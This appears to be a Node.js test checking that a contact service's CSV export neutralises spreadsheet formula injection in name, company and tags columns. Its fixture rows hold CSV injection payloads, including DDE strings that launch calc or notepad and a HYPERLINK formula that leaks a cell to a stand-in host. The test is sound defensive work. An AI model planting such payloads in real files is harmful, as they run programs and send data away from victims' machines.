'use strict';
// CWE-1236 Improper Neutralization of Formula Elements in a CSV File; OWASP ASVS 5.0 V1.2.10; OWASP Top 10:2025 A05.
// The export is opened in Excel, and the values come from files anybody may have uploaded: a cell that starts with
// =, +, - or @ is run as a formula (=HYPERLINK can send data away, DDE payloads can start programs). Every exported
// name, company and tags cell must not start with a formula character, and must still hold the original text, so a
// leading single quote (what ASVS asks for) and any other neutralisation that keeps the text both pass. The phone
// column is not tested: "+48 600 100 200" is a legitimate phone number.
const test = require('node:test');
const assert = require('node:assert');
const { withService } = require('./_svc.js');

const FORMULA_START = /^[=+\-@\t\r\0]/;

const ROWS = [
  { email: 'f1@example.com', name: '=1+2', company: 'Acme', tags: '' },
  { email: 'f2@example.com', name: '@SUM(1+1)*cmd|\' /C calc\'!A0', company: "=cmd|' /C calc'!A0", tags: 'vip' },
  { email: 'f3@example.com', name: '+48+cmd|\' /C notepad\'!A1', company: '-2+3+cmd|\' /C calc\'!A0', tags: '=HYPERLINK(0);vip' },
  { email: 'f4@example.com', name: '=HYPERLINK("http://x.example/?leak="&A1,"open")', company: '@foo', tags: '-1;+2' },
  { email: 'f5@example.com', name: 'Normal Name', company: 'Normal Company', tags: 'north' },
];

test('exported cells never start a formula', async () => {
  await withService(async ({ anna, api }) => {
    const res = await api.importRows(anna.key, [['email', 'name', 'company', 'tags'], ...ROWS.map((r) => [r.email, r.name, r.company, r.tags])]);
    assert.strictEqual(res.status, 200, res.text);
    assert.strictEqual(res.json.created, ROWS.length, res.text);

    const exported = await api.exportRows(anna.key);
    assert.strictEqual(exported.length, ROWS.length, `the export has ${exported.length} rows`);
    for (const row of ROWS) {
      const cells = exported.find((r) => r.email.includes(row.email));
      assert.ok(cells, `${row.email} is not in the export`);
      for (const column of ['name', 'company', 'tags']) {
        const cell = cells[column];
        // Tags may be neutralised one by one ("'=a;'-b"), so each tag's text must be in the cell, not the joined text.
        const texts = column === 'tags' ? row.tags.split(';').filter(Boolean) : [row[column]];
        assert.ok(texts.every((text) => cell.includes(text)),`${row.email} ${column}: the export lost the text ${JSON.stringify(row[column])}, it has ${JSON.stringify(cell)}`);
        assert.ok(!FORMULA_START.test(cell), `${row.email} ${column}: the exported cell ${JSON.stringify(cell)} starts a formula`);
      }
    }
    const normal = exported.find((r) => r.email.includes('f5@example.com'));
    assert.deepStrictEqual([normal.name, normal.company, normal.tags], ['Normal Name', 'Normal Company', 'north'], 'ordinary text must stay as it is');
  });
});
